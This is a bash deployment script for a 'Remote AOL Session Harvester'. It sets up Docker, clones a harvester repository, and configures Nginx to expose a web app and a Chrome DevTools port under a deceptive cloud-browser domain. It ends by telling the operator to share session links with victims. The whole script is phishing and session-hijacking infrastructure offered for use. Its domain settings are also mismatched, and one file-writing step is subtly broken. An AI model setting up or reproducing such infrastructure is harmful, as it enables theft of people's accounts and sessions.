# deploy.sh
#!/bin/bash

echo "Setting up Remote AOL Session Harvester on VPS..."

# 1. Install Docker
curl -fsSL https://get.docker.com -o get-docker.sh
sh get-docker.sh

# 2. Clone repository
git clone https://github.com/your-repo/remote-aol-harvester
cd remote-aol-harvester

# 3. Build and run
docker-compose up -d

# 4. Setup Nginx reverse proxy
sudo apt install nginx -y
sudo cat > /etc/nginx/sites-available/session-harvester << EOF
server {
    listen 80;
    server_name ultimate-cloudbrowser.space;
    
    location / {
        proxy_pass http://localhost:5000;
        proxy_set_header Host $host;
        proxy_set_header X-Real-IP $remote_addr;
    }
    
    location /chrome {
        proxy_pass http://localhost:9222;
        proxy_set_header Host $host;
        proxy_set_header Upgrade $http_upgrade;
        proxy_set_header Connection "upgrade";
    }
}
EOF

sudo ln -s /etc/nginx/sites-available/session-harvester /etc/nginx/sites-enabled/
sudo nginx -s reload

# 5. Setup SSL
sudo apt install certbot python3-certbot-nginx -y
sudo certbot --nginx -d your-vps-domain.com

echo "Deployment complete!"
echo "Access your harvester at: https://ultimate-cloudbrowser.space"
echo "Share session links with victims"
